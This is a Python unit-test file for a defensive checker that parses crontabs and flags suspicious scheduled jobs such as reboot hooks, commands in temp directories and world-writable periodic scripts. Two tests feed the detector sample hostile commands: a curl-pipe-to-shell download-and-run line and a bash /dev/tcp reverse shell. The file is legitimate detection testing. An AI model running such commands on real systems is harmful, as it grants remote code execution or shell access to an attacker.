import os
import tempfile
import unittest
from unittest import mock

import check_cron as cc
from check_cron import (
    command_flags,
    cron_section,
    parse_crontab,
    schedule_words,
    user_crontab_jobs,
)


def runner_returning(rc, out):
    return lambda args: (rc, out)


class ParseCrontabTests(unittest.TestCase):
    def test_parse_reboot(self):
        jobs = parse_crontab("@reboot /tmp/x\n")
        self.assertEqual(len(jobs), 1)
        self.assertEqual(jobs[0].schedule, "@reboot")
        self.assertEqual(jobs[0].command, "/tmp/x")

    def test_parse_at_daily(self):
        jobs = parse_crontab("@daily /usr/bin/backup.sh\n")
        self.assertEqual(jobs[0].schedule, "@daily")
        self.assertEqual(jobs[0].command, "/usr/bin/backup.sh")

    def test_parse_five_field(self):
        jobs = parse_crontab("30 2 * * * /usr/bin/backup.sh --full\n")
        self.assertEqual(jobs[0].schedule, "30 2 * * *")
        self.assertEqual(jobs[0].command, "/usr/bin/backup.sh --full")

    def test_parse_etc_crontab_user_field(self):
        jobs = parse_crontab("0 3 * * * root /usr/sbin/job\n", has_user=True)
        self.assertEqual(jobs[0].command, "/usr/sbin/job")
        self.assertEqual(jobs[0].user, "root")

    def test_parse_at_special_with_user(self):
        # /etc/crontab @-specials still carry a user column.
        jobs = parse_crontab("@reboot alice /usr/local/bin/x\n", has_user=True)
        self.assertEqual(jobs[0].schedule, "@reboot")
        self.assertEqual(jobs[0].user, "alice")
        self.assertEqual(jobs[0].command, "/usr/local/bin/x")

    def test_parse_at_special_no_user_unchanged(self):
        jobs = parse_crontab("@reboot /tmp/x\n")  # user crontab: no user column
        self.assertEqual(jobs[0].command, "/tmp/x")
        self.assertIsNone(jobs[0].user)

    def test_parse_skips_comments_blanks_env(self):
        text = "# a comment\n\nPATH=/usr/bin:/bin\nSHELL=/bin/sh\n@reboot /tmp/x\n"
        jobs = parse_crontab(text)
        self.assertEqual(len(jobs), 1)
        self.assertEqual(jobs[0].command, "/tmp/x")

    def test_lineno_tracked(self):
        jobs = parse_crontab("# c\n@reboot /tmp/x\n30 2 * * * /b\n")
        self.assertEqual([j.lineno for j in jobs], [2, 3])


class ScheduleWordsTests(unittest.TestCase):
    def test_specials(self):
        self.assertEqual(schedule_words("@reboot"), "at every reboot")
        self.assertEqual(schedule_words("@daily"), "daily")

    def test_raw(self):
        self.assertEqual(schedule_words("30 2 * * *"), "30 2 * * *")


class CommandFlagsTests(unittest.TestCase):
    def test_malicious_command_flagged(self):
        from check_shell import FLAG_DOWNLOAD_RUN
        self.assertIn(FLAG_DOWNLOAD_RUN, command_flags("curl http://x | sh"))

    def test_reverse_shell_command_flagged(self):
        from check_shell import FLAG_REVERSE_SHELL
        self.assertIn(FLAG_REVERSE_SHELL,
                      command_flags("bash -i >& /dev/tcp/10.0.0.1/9001 0>&1"))

    def test_command_in_tmp_flagged(self):
        self.assertIn(cc.FLAG_CMD_TEMP, command_flags("/tmp/x --go"))
        self.assertIn(cc.FLAG_CMD_TEMP, command_flags("/Users/Shared/x"))

    def test_plain_command_not_temp_flagged(self):
        self.assertEqual(command_flags("echo hi"), [])
        self.assertEqual(command_flags("/usr/bin/backup.sh"), [])


class RunCrontabTests(unittest.TestCase):
    def test_missing_binary_does_not_crash(self):
        # A missing/unrunnable crontab must not raise out of the check.
        rc, out = cc.run_crontab(["/nonexistent/pershunt-crontab-xyz", "-l"])
        self.assertNotEqual(rc, 0)
        self.assertEqual(out, "")


class UserCrontabJobsTests(unittest.TestCase):
    def test_no_crontab_yields_nothing(self):
        jobs = user_crontab_jobs(runner_returning(1, "crontab: no crontab for alice\n"))
        self.assertEqual(jobs, [])

    def test_jobs_parsed(self):
        jobs = user_crontab_jobs(runner_returning(0, "@reboot /tmp/x\n30 2 * * * /b\n"))
        self.assertEqual(len(jobs), 2)


class CronSectionTests(unittest.TestCase):
    def setUp(self):
        # Keep the machine's own cron files out: Linux has jobs in /etc/cron.d.
        for name, value in (("SYSTEM_CRONTAB", "/no/such/crontab"),
                            ("CRON_D_DIR", "/no/such/cron.d"),
                            ("PERIODIC_DIRS", [])):
            patcher = mock.patch.object(cc, name, value)
            patcher.start()
            self.addCleanup(patcher.stop)

    def section(self, crontab_text, rc=0, **kw):
        return cron_section("/Users/alice",
                            runner=runner_returning(rc, crontab_text), **kw)

    def test_reboot_job_flagged_and_reported(self):
        s = self.section("@reboot /tmp/pershunt-demo  # x\n")
        self.assertEqual(len(s.findings), 1)
        f = s.findings[0]
        self.assertEqual(f.name, "crontab:1")
        self.assertEqual(f.trigger, "at every reboot")
        self.assertIn(cc.FLAG_REBOOT, f.flags)
        self.assertIn(cc.FLAG_CMD_TEMP, f.flags)

    def test_benign_job_reported_unflagged(self):
        s = self.section("0 3 * * * /usr/bin/backup.sh\n")
        self.assertEqual(len(s.findings), 1)
        self.assertEqual(s.findings[0].flags, [])
        self.assertEqual(s.findings[0].detail, "/usr/bin/backup.sh")

    def test_no_crontab_no_findings(self):
        s = self.section("crontab: no crontab for alice\n", rc=1)
        self.assertEqual(s.findings, [])

    def test_section_identity(self):
        s = self.section("", rc=1)
        self.assertEqual(s.key, "cron")
        self.assertEqual(s.title, "Cron and scheduled jobs")
        self.assertIn("cron", s.explanation.lower())
        self.assertIn("Scheduled Tasks", s.explanation)

    def test_missing_periodic_dirs_yield_nothing(self):
        # Point the periodic list at dirs that don't exist.
        with mock.patch.object(cc, "PERIODIC_DIRS",
                               [("/no/such/daily", "daily")]):
            s = self.section("", rc=1)
        self.assertEqual(s.findings, [])

    def test_world_writable_periodic_script_flagged(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        script = os.path.join(tmp.name, "100.clean")
        with open(script, "w") as f:
            f.write("#!/bin/sh\n")
        with mock.patch.object(cc, "PERIODIC_DIRS", [(tmp.name, "daily")]):
            s = cron_section("/Users/alice", runner=runner_returning(1, ""),
                             writable=lambda p: p == script)
        periodic = [f for f in s.findings if f.source == script]
        self.assertEqual(len(periodic), 1)
        self.assertIn(cc.FLAG_WRITABLE, periodic[0].flags)
        self.assertEqual(periodic[0].runs_as, "root")


if __name__ == "__main__":
    unittest.main()
